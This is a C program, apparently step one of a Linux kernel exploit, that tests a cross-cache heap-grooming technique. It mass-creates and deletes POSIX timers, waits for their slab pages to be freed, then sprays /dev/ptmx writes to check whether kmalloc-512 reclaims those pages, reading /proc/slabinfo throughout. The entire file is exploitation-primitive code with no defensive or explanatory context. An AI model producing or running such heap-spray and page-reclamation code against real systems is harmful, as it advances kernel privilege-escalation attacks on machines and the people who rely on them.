/* 第 1 步：kmalloc-512 能否吃掉刚归还的 posix order-1 页
 *   12000 timer -> delete -> 轮询 slabdata 回基线 -> CPU5 上喷 ptmx(440B)
 *   观察：posix slabdata 停在基线，kmalloc-512 slabdata 是否增长
 */
#define _GNU_SOURCE
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <time.h>
#include <unistd.h>

static long slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char l[512];
    long sd = -1;
    size_t nl = strlen(name);
    if (!f)
        return -1;
    while (fgets(l, sizeof l, f)) {
        if (strncmp(l, name, nl) || l[nl] != ' ')
            continue;
        {
            char *p = strstr(l, "slabdata");
            if (p)
                sd = atol(p + 8);
        }
        break;
    }
    fclose(f);
    return sd;
}

static void pin(int c)
{
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(c, &s);
    sched_setaffinity(0, sizeof s, &s);
}

#define NT 12000
static timer_t t[NT];

int main(int argc, char **argv)
{
    struct sigevent sev;
    struct rlimit rl = { 12000, 12000 };
    int want = (argc > 1) ? atoi(argv[1]) : 6000;
    int wlen = (argc > 2) ? atoi(argv[2]) : 440;
    static int pf[8192];
    char *buf;
    int i, ok = 0, nf = 0, ms;
    long p0, k0, p1, k1, k2;

    setvbuf(stdout, NULL, _IONBF, 0);
    setrlimit(RLIMIT_NOFILE, &rl);
    pin(5);
    memset(&sev, 0, sizeof sev);
    sev.sigev_notify = SIGEV_NONE;
    buf = malloc(wlen + 64);
    memset(buf, 0x41, wlen);
    if (want > 7000)
        want = 7000;

    p0 = slabs("posix_timers_cache");
    k0 = slabs("kmalloc-512");
    printf("base    posix=%ld kmalloc512=%ld\n", p0, k0);

    for (i = 0; i < NT; i++)
        if (timer_create(CLOCK_MONOTONIC, &sev, &t[i]) == 0)
            ok++;
    printf("alloc   timers=%d posix=%ld\n", ok, slabs("posix_timers_cache"));
    for (i = 0; i < NT; i++)
        if (t[i])
            timer_delete(t[i]);
    for (ms = 0; ms < 500; ms += 10) {
        usleep(10000);
        p1 = slabs("posix_timers_cache");
        if (p1 <= p0 + 8)
            break;
    }
    k1 = slabs("kmalloc-512");
    printf("freed   after=%dms posix=%ld kmalloc512=%ld\n", ms, p1, k1);

    for (i = 0; i < want; i++) {
        int f = open("/dev/ptmx", O_RDWR | O_NOCTTY);
        if (f < 0)
            break;
        if (write(f, buf, wlen) != wlen)
            break;
        pf[nf++] = f;
    }
    k2 = slabs("kmalloc-512");
    printf("spray   ptys=%d len=%d posix=%ld kmalloc512=%ld (delta=%+ld)\n", nf,
           wlen, slabs("posix_timers_cache"), k2, k2 - k1);
    return 0;
}
